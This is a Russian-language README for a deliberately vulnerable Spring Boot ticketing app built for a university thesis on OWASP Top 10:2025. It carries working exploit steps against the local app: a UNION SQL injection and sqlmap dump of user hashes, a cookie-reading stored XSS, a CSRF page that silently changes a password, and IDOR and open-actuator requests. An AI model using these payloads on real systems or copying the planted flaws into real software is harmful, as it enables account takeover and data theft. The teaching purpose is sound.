<div align="center">

# 🎟️ Events — учебная **уязвимая** версия

### `events-vuln` — намеренно небезопасное веб‑приложение для демонстрации OWASP Top 10:2025

[![Java](https://img.shields.io/badge/Java-21-007396?style=flat-square&logo=openjdk&logoColor=white)](https://openjdk.org/projects/jdk/21/)
[![Spring Boot](https://img.shields.io/badge/Spring_Boot-3.3.5-6DB33F?style=flat-square&logo=springboot&logoColor=white)](https://spring.io/projects/spring-boot)
[![Thymeleaf](https://img.shields.io/badge/Thymeleaf-3.x-005F0F?style=flat-square&logo=thymeleaf&logoColor=white)](https://www.thymeleaf.org/)
[![H2](https://img.shields.io/badge/H2-Database-blue?style=flat-square)](https://h2database.com/)
[![Maven](https://img.shields.io/badge/Maven-3.9-C71A36?style=flat-square&logo=apachemaven&logoColor=white)](https://maven.apache.org/)
[![License: MIT](https://img.shields.io/badge/License-MIT-yellow.svg?style=flat-square)](LICENSE)
[![Status](https://img.shields.io/badge/status-educational-orange?style=flat-square)]()
[![Security](https://img.shields.io/badge/security-INTENTIONALLY%20VULNERABLE-red?style=flat-square&logo=hackthebox&logoColor=white)]()

**Учебное веб‑приложение для дипломной работы** — Ecaterina Cucicovscaia · USM, FMI, гр. IAFR2202.
Платформа для размещения мероприятий и продажи билетов, в которой **намеренно реализованы дефекты безопасности** для воспроизведения уязвимостей из OWASP Top 10:2025 и CWE Top 25 (2025).

[🛡️ Защищённая версия → `events-secure`](https://github.com/EcaterinaCucicovscaia/events-secure)

</div>

---

> [!CAUTION]
> **Этот проект небезопасен по дизайну.**
> Запускать **только локально**, в изолированной среде, исключительно в учебных целях.
> **Не разворачивать в открытом интернете.** Уязвимости задокументированы и легко эксплуатируются.

---

## 📚 Содержание

- [Назначение](#-назначение)
- [Стек](#-стек)
- [Быстрый запуск](#-быстрый-запуск)
- [Тестовые пользователи](#-тестовые-пользователи)
- [Карта уязвимостей](#-карта-уязвимостей)
- [Сценарии эксплуатации](#-сценарии-эксплуатации)
  - [1. SQL‑инъекция в поиске](#1-sql-инъекция-в-поиске-мероприятий)
  - [2. Stored XSS](#2-stored-xss-в-описании-мероприятия)
  - [3. CSRF на смене пароля](#3-csrf-на-смене-пароля)
  - [4. IDOR в REST‑эндпоинте заказов](#4-idor-в-rest-эндпоинте-заказов)
  - [5. Слабая аутентификация и сессии](#5-слабая-аутентификация-и-сессии)
  - [6. Open Actuator и open H2 console](#6-open-actuator--open-h2-console)
  - [7. Уязвимая зависимость commons‑text 1.9](#7-уязвимая-зависимость-commons-text-19)
- [Структура проекта](#-структура-проекта)
- [Что устранено в защищённой версии](#-что-устранено-в-защищённой-версии)
- [Автор и контекст](#-автор-и-контекст)
- [Лицензия](#-лицензия)

---

## 🎯 Назначение

`events-vuln` — это **левая половина эксперимента «до и после»**, на котором построена практическая часть диплома.
Каждая уязвимость в этом репозитории имеет «двойника» в [`events-secure`](https://github.com/EcaterinaCucicovscaia/events-secure) — с устранённой проблемой и пояснением, какой механизм её закрыл.

Цели проекта:

- 🔍 показать **семь категорий OWASP Top 10:2025** на реальном Spring‑приложении, а не на синтетических примерах;
- 🧪 предоставить **воспроизводимые сценарии эксплуатации** для статического (SpotBugs + Find‑Sec‑Bugs) и динамического (OWASP ZAP, sqlmap) анализа;
- 📊 собрать **базовый замер** для сравнения с защищённой версией в гл. III диплома.

---

## 🧰 Стек

| Компонент | Версия | Роль |
|---|---|---|
| Java | **21** | Платформа |
| Spring Boot | **3.3.5** | Веб‑фреймворк |
| Spring MVC + Thymeleaf | — | Серверный рендеринг |
| Spring Data JPA + Hibernate | 6.x | ORM |
| H2 (file‑based) | — | Встроенная БД (`./data/events`) |
| Maven | 3.9+ | Сборка |
| SpotBugs + Find‑Sec‑Bugs | 4.8 / 1.13 | SAST‑анализ |

> ⚠️ **Намеренно зафиксированная уязвимая зависимость:** `commons-text:1.9` (CVE‑2022‑42889 / Text4Shell).

---

## 🚀 Быстрый запуск

```bash
git clone https://github.com/EcaterinaCucicovscaia/events-vuln.git
cd events-vuln
mvn -DskipTests package
java -jar target/events-vuln-0.1.0-SNAPSHOT.jar
```

Приложение поднимется на **`http://localhost:8090`**.

База H2 — файл `./data/events.mv.db`. Удалите его, чтобы пересоздать с начальными данными.

> 💡 Запускайте параллельно с [`events-secure`](https://github.com/EcaterinaCucicovscaia/events-secure) (порт `8091`) — так удобно сравнивать поведение «до и после» в одном браузере.

---

## 👤 Тестовые пользователи

| Логин | Пароль | Роль |
|:---|:---|:---|
| `alice` | `alice123` | USER |
| `bob` | `bob123` | USER |
| `organizer` | `org123` | ORGANIZER |
| `admin` | `admin` | ADMIN |

Пользователи создаются автоматически при первом старте (см. `DataSeeder`).

---

## 🗺️ Карта уязвимостей

| # | OWASP Top 10:2025 | CWE | Где живёт |
|:--:|:---|:---|:---|
| 1 | **A05** Injection (SQL) | CWE‑89 | `EventService#searchVulnerable` — поиск `/events?q=` |
| 2 | **A05** Injection (XSS, stored) | CWE‑79 | `events/view.html` — `th:utext="${event.description}"` |
| 3 | **A01** Broken Access Control / CSRF | CWE‑352 | `ProfileController#changePassword` — без CSRF‑токена |
| 4 | **A01** Broken Access Control / IDOR | CWE‑639 | `OrderRestController#get` — нет проверки владельца |
| 5 | **A07** Identification & Auth Failures | CWE‑916, CWE‑307, CWE‑384 | `PasswordHasher` (MD5 без соли), `AuthService#login` (нет rate‑limit, нет пересоздания сессии) |
| 6 | **A02** Security Misconfiguration | CWE‑200 | `application.yml` — `/actuator/**` открыт публично, `/h2-console` доступен, cookie без `HttpOnly`/`Secure`/`SameSite` |
| 7 | **A03** Software Supply Chain Failures | CVE‑2022‑42889 | `pom.xml` — `commons-text:1.9` (Text4Shell) |

---

## 💣 Сценарии эксплуатации

### 1) SQL‑инъекция в поиск мероприятий

Откройте `/events?q=` со специальным значением:

```
'%20UNION%20SELECT%20id,%20username,%20password_hash,%20'XXX',%20'2030-01-01%2000:00:00',%200,%200,%200,%20'PUBLISHED'%20FROM%20users--
```

В выдаче появятся имена пользователей и MD5‑хеши паролей (вместо названий мероприятий и описаний).

Автоматизация через **sqlmap**:

```bash
sqlmap -u "http://localhost:8090/events?q=test" -p q --dbms=h2 --dump -T users
```

### 2) Stored XSS в описании мероприятия

1. Войдите как `organizer` / `org123`.
2. Откройте `/events/new` и в поле описания введите:
   ```html
   <script>alert('XSS by ' + document.cookie)</script>
   ```
3. Откройте созданное мероприятие — скрипт сработает у каждого посетителя страницы.

### 3) CSRF на смене пароля

В новой пустой папке создайте файл `attacker.html`:

```html
<!DOCTYPE html>
<html>
<body>
<h1>Хорошая статья про коды Spring Security</h1>
<form action="http://localhost:8090/profile/password" method="POST" id="x">
  <input type="hidden" name="newPassword" value="hacked123">
</form>
<script>document.getElementById('x').submit()</script>
</body>
</html>
```

Откройте этот файл в браузере, в котором вы уже авторизованы как `alice`. Пароль будет тихо изменён на `hacked123`. Для подтверждения попробуйте войти заново со старым и новым паролем.

### 4) IDOR в REST‑эндпоинте заказов

1. Войдите как `alice`. Купите билет на мероприятие — получите свой order_id, например `1`.
2. Войдите в другом окне как `bob`. Через инструмент типа Postman или curl запросите чужой заказ:
   ```bash
   curl -b "JSESSIONID=<bob_session>" http://localhost:8090/api/orders/1
   ```
   Ответ — JSON с данными заказа alice, хотя bob не его владелец.

### 5) Слабая аутентификация и сессии

- Хеши паролей в `users.password_hash` — **MD5 без соли** (можно посмотреть через `/h2-console`, JDBC URL `jdbc:h2:file:./data/events`, логин `sa` без пароля).
- Можно перебирать пароли **неограниченно**: `failed_logins` инкрементируется, но блокировки нет.
- После входа `JSESSIONID` тот же, что был до входа — это **session fixation**.

### 6) Open Actuator + open H2 console

```bash
curl http://localhost:8090/actuator/env | jq .
curl http://localhost:8090/actuator/beans
```

Все эндпоинты Actuator выставлены наружу **без аутентификации**.

H2 console доступна на `http://localhost:8090/h2-console` без пароля; параметр `web-allow-others: true` разрешает доступ с других хостов.

### 7) Уязвимая зависимость commons‑text 1.9

В `pom.xml` зафиксирована устаревшая версия `commons-text:1.9` с **CVE‑2022‑42889 (Text4Shell)**. Для подтверждения:

```bash
mvn org.owasp:dependency-check-maven:check
```

или (без локальной установки плагина):

```bash
mvn dependency:tree | grep commons-text
```

---

## 🗂️ Структура проекта

```
src/main/java/md/usm/events/
├── EventsVulnApplication.java
├── config/             # AuthFilter, WebConfig, DataSeeder
├── domain/             # JPA-сущности (User, Event, Order, AuditLog, ...)
├── repository/         # Spring Data JPA
├── service/            # AuthService, EventService, OrderService, PasswordHasher
└── web/
    ├── HomeController, AuthController, EventController, OrderController, ProfileController
    ├── api/OrderRestController
    └── dto/OrderDto

src/main/resources/
├── application.yml
├── static/css/app.css
└── templates/          # Thymeleaf
```

---

## 🛡️ Что устранено в защищённой версии

В [`events-secure`](https://github.com/EcaterinaCucicovscaia/events-secure) каждая уязвимость закрыта средствами из главы III диплома:

| Категория | Решение |
|---|---|
| SQL Injection | JPQL `@Param` + Hibernate PreparedStatement |
| Stored XSS | OWASP Java HTML Sanitizer (белый список) |
| CSRF | Spring Security 6 — CSRF‑токен по умолчанию во всех формах |
| IDOR | `@PreAuthorize` + кастомный `OrderSecurity` |
| Auth | BCrypt(12), `changeSessionId()`, ввод текущего пароля |
| Misconfiguration | `/h2-console` отключена, Actuator за `ADMIN`, security headers (CSP, HSTS, ...) |
| Supply chain | `commons-text:1.12.0`, OWASP Dependency‑Check, CycloneDX SBOM |

> 📖 Полное «до и после» — в `README.md` репозитория [`events-secure`](https://github.com/EcaterinaCucicovscaia/events-secure) и в главе III дипломной работы.

---

## 👩‍🎓 Автор и контекст

| | |
|---|---|
| **Автор** | Ecaterina Cucicovscaia |
| **Университет** | Universitatea de Stat din Moldova (USM) |
| **Факультет** | Faculty of Mathematics and Computer Science (FMI) |
| **Группа** | IAFR2202 |
| **Тема диплома** | Уязвимости в современных веб‑приложениях и методы их предотвращения |
| **Научный руководитель** | A. Гладей |
| **Год** | 2026 |

---

## 📄 Лицензия

[MIT](LICENSE) — для использования в учебных и исследовательских целях.

См. также [`SECURITY.md`](SECURITY.md) — почему этот репозиторий **не принимает security‑отчёты**.
